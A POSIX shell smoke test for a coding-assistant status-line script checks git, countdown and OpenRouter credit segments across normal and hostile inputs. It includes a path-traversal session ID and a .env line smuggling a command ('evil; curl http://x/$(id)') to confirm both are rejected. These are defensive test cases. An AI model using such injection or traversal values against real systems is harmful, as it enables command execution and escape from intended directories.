#!/bin/sh
# Smoke test for the eclipse status line.
#
# Runs statusline-command.sh under whatever /bin/sh invokes THIS file (busybox
# ash, dash, …) and asserts it executes cleanly — exit 0, empty stderr, non-empty
# output — across normal and hostile inputs. CI (.github/workflows/ci.yml) runs it
# under busybox (Alpine) and dash+gawk (Debian) to guard POSIX-shell portability.
#
# Run locally with:  sh test/smoke.sh

here=$(CDPATH= cd "$(dirname "$0")/.." && pwd)
SL="$here/statusline-command.sh"
TMP=$(mktemp -d)
HOME="$TMP/home"; XDG_CACHE_HOME="$TMP/cache"; export HOME XDG_CACHE_HOME
mkdir -p "$HOME"
unset OPENROUTER_API_KEY OPENROUTER_CREDITS_URL CRACK_DEADLINE   # a dev machine's env must not leak in
fail=0
M='"model":{"display_name":"Opus 4.8 (1M context)","id":"x"}'

# check LABEL JSON [COLUMNS]
check() {
  printf '%s' "$2" | COLUMNS="${3:-160}" sh "$SL" >"$TMP/out" 2>"$TMP/err"
  rc=$?; ok=1
  [ "$rc" = 0 ]     || { echo "FAIL $1: exit $rc"; ok=0; }
  [ -s "$TMP/err" ] && { echo "FAIL $1: stderr -> $(cat "$TMP/err")"; ok=0; }
  [ -s "$TMP/out" ] || { echo "FAIL $1: empty output"; ok=0; }
  if [ "$ok" = 1 ]; then echo "ok   $1"; else fail=1; fi
}

# a small real repo so line 2 (git) renders, with a long subject for truncation
R="$TMP/repo"; mkdir -p "$R"
git -c init.defaultBranch=main init -q "$R"
git -C "$R" config user.email ci@example.com
git -C "$R" config user.name ci
echo x > "$R/f"; git -C "$R" add f
git -C "$R" commit -qm "initial commit with a deliberately long subject line for truncation"

check repo      "{\"session_id\":\"s1\",\"cwd\":\"$R\",$M,\"effort\":{\"level\":\"xhigh\"},\"context_window\":{\"remaining_percentage\":63,\"context_window_size\":1000000},\"rate_limits\":{\"five_hour\":{\"used_percentage\":11,\"resets_at\":9999999999}}}"
check repo-hit  "{\"session_id\":\"s1\",\"cwd\":\"$R\",$M}"
check nonrepo   "{\"session_id\":\"s2\",\"cwd\":\"/tmp\",$M}"
check minimal   "{\"session_id\":\"s3\",\"cwd\":\"/tmp\",$M}"
check float     "{\"session_id\":\"s4\",\"cwd\":\"/tmp\",$M,\"context_window\":{\"remaining_percentage\":63.4,\"context_window_size\":1000000.9}}"
check garbage   "not valid json {{{"
check traversal "{\"session_id\":\"../../pwn\",\"cwd\":\"/tmp\",$M}"
check narrow    "{\"session_id\":\"s5\",\"cwd\":\"$R\",$M}" 24

# crack: the lid-closed no-sleep segment, driven through its CRACK_DEADLINE test
# seam. ∞ when armed forever, cigarette + countdown when timed, hidden when the
# deadline is stale or garbage. (Glyphs: cigarette U+ED8C, infinity U+221E.)
CRACK_DEADLINE="$TMP/crack.deadline"; export CRACK_DEADLINE
CIG=$(printf '\356\266\214'); CINF=$(printf '\342\210\236')
J="{\"session_id\":\"s6\",\"cwd\":\"/tmp\",$M}"
printf 'inf\n' > "$CRACK_DEADLINE"
check crack-inf "$J"
grep -q "$CINF" "$TMP/out" || { echo "FAIL crack-inf: infinity glyph missing"; fail=1; }
printf '%s\n' "$(( $(date +%s) + 114*60 ))" > "$CRACK_DEADLINE"
check crack-timed "$J"
grep -q "$CIG" "$TMP/out" || { echo "FAIL crack-timed: cigarette glyph missing"; fail=1; }
# a very long arm must render in days ("3d 4h"); the +30s pads out clock drift
printf '%s\n' "$(( $(date +%s) + 3*86400 + 4*3600 + 30 ))" > "$CRACK_DEADLINE"
check crack-days "$J"
grep -q "3d 4h" "$TMP/out" || { echo "FAIL crack-days: expected a 3d 4h countdown"; fail=1; }
printf '1\n' > "$CRACK_DEADLINE"
check crack-stale "$J"
grep -q "$CIG" "$TMP/out" && { echo "FAIL crack-stale: segment should hide past the deadline"; fail=1; }
printf 'bogus junk\n' > "$CRACK_DEADLINE"
check crack-junk "$J"
grep -q "$CIG" "$TMP/out" && { echo "FAIL crack-junk: segment should hide on garbage"; fail=1; }
rm -f "$CRACK_DEADLINE"; unset CRACK_DEADLINE

# openrouter: the dollar-credits segment, read path first — a FRESH cache file
# (integer cents) means no background fetch fires, so these run offline. Then
# the fetch path end-to-end through the OPENROUTER_CREDITS_URL file:// seam.
# (Glyph: dollar U+F155.)
USD=$(printf '\357\205\225')
OPENROUTER_API_KEY="sk-or-smoke-test"; export OPENROUTER_API_KEY
orfile="$XDG_CACHE_HOME/claude-statusline/openrouter.credits"
mkdir -p "${orfile%/*}"
J="{\"session_id\":\"s7\",\"cwd\":\"/tmp\",$M}"
printf '104350\n' > "$orfile"
check or-cached "$J"
grep -q "$USD 1043.50" "$TMP/out" || { echo "FAIL or-cached: expected 1043.50"; fail=1; }
# leading zeros must not parse as octal, and cents must zero-pad
printf '0007\n' > "$orfile"
check or-cents "$J"
grep -q "$USD 0.07" "$TMP/out" || { echo "FAIL or-cents: expected 0.07"; fail=1; }
printf 'NaN dollars\n' > "$orfile"
check or-junk "$J"
grep -q "$USD" "$TMP/out" && { echo "FAIL or-junk: segment should hide on garbage"; fail=1; }
printf '104350\n' > "$orfile"
unset OPENROUTER_API_KEY
check or-nokey "$J"
grep -q "$USD" "$TMP/out" && { echo "FAIL or-nokey: segment should hide without the key"; fail=1; }
if command -v curl >/dev/null 2>&1; then
  OPENROUTER_API_KEY="sk-or-smoke-test"; export OPENROUTER_API_KEY
  printf '{"data":{"total_credits":12.5,"total_usage":2.15}}' > "$TMP/credits.json"
  OPENROUTER_CREDITS_URL="file://$TMP/credits.json"; export OPENROUTER_CREDITS_URL
  rm -f "$orfile"
  check or-fetch-arm "$J"                       # a missing cache arms the background fetch
  i=0; while [ "$i" -lt 40 ] && ! [ -s "$orfile" ]; do sleep 0.1; i=$((i + 1)); done
  [ "$(cat "$orfile" 2>/dev/null)" = "1035" ] || { echo "FAIL or-fetch-arm: cache holds '$(cat "$orfile" 2>/dev/null)', wanted 1035 cents"; fail=1; }
  check or-fetched "$J"
  grep -q "$USD 10.35" "$TMP/out" || { echo "FAIL or-fetched: expected 10.35"; fail=1; }
  # the `keychain` sentinel: the real key is resolved inside the detached fetch
  # via the sanctioned wrapper ~/.claude/bin/openrouter-key (never security(1)
  # directly). A fake wrapper under $HOME stands in for the keychain, so this
  # also runs on Linux CI
  mkdir -p "$HOME/.claude/bin"
  printf '#!/bin/sh\necho sk-or-keychain-test\n' > "$HOME/.claude/bin/openrouter-key"; chmod +x "$HOME/.claude/bin/openrouter-key"
  OPENROUTER_API_KEY=keychain; export OPENROUTER_API_KEY
  rm -f "$orfile"
  check or-keychain-arm "{\"session_id\":\"s11\",\"cwd\":\"/tmp\",$M}"
  i=0; while [ "$i" -lt 40 ] && ! [ -s "$orfile" ]; do sleep 0.1; i=$((i + 1)); done
  [ "$(cat "$orfile" 2>/dev/null)" = "1035" ] || { echo "FAIL or-keychain-arm: cache holds '$(cat "$orfile" 2>/dev/null)', wanted 1035 cents"; fail=1; }
  check or-keychain "{\"session_id\":\"s11\",\"cwd\":\"/tmp\",$M}"
  grep -q "$USD 10.35" "$TMP/out" || { echo "FAIL or-keychain: expected 10.35"; fail=1; }
  rm -f "$HOME/.claude/bin/openrouter-key"
  unset OPENROUTER_API_KEY OPENROUTER_CREDITS_URL
else
  echo "skip or-fetch (no curl)"
fi
# the key may also come from a .env at/above the session cwd (read, never
# sourced): found from a subdirectory, unquoted, and a hostile value must be
# rejected by the charset whitelist (it would otherwise reach a curl header)
envroot="$TMP/envproj"; mkdir -p "$envroot/sub"
printf 'FOO=bar\nexport OPENROUTER_API_KEY="sk-or-dotenv-test"\n' > "$envroot/.env"
printf '104350\n' > "$orfile"
check or-dotenv "{\"session_id\":\"s8\",\"cwd\":\"$envroot/sub\",$M}"
grep -q "$USD 1043.50" "$TMP/out" || { echo "FAIL or-dotenv: key in ../.env not picked up"; fail=1; }
printf 'OPENROUTER_API_KEY=evil; curl http://x/$(id)\n' > "$envroot/.env"
check or-dotenv-hostile "{\"session_id\":\"s9\",\"cwd\":\"$envroot/sub\",$M}"
grep -q "$USD" "$TMP/out" && { echo "FAIL or-dotenv-hostile: hostile key must be rejected"; fail=1; }
printf 'OPENROUTER_API_KEY=sk-or-crlf-test\r\n' > "$envroot/.env"
check or-dotenv-crlf "{\"session_id\":\"s10\",\"cwd\":\"$envroot/sub\",$M}"
grep -q "$USD 1043.50" "$TMP/out" || { echo "FAIL or-dotenv-crlf: CRLF .env should still work"; fail=1; }
rm -rf "$envroot"

# security: every cache filename must be sanitized and stay inside the private dir
cdir="$XDG_CACHE_HOME/claude-statusline"
if [ -d "$cdir" ]; then
  for f in "$cdir"/*; do
    [ -e "$f" ] || continue
    case "${f##*/}" in *[!A-Za-z0-9_.-]*) echo "FAIL: unsafe cache filename: ${f##*/}"; fail=1 ;; esac
  done
else
  echo "FAIL: cache dir was not created"; fail=1
fi
[ -e "$XDG_CACHE_HOME/pwn.cache" ] && { echo "FAIL: traversal escaped the private cache dir"; fail=1; }

rm -rf "$TMP"
if [ "$fail" = 0 ]; then echo "ALL SMOKE CHECKS PASSED"; else echo "SMOKE TEST FAILED"; exit 1; fi
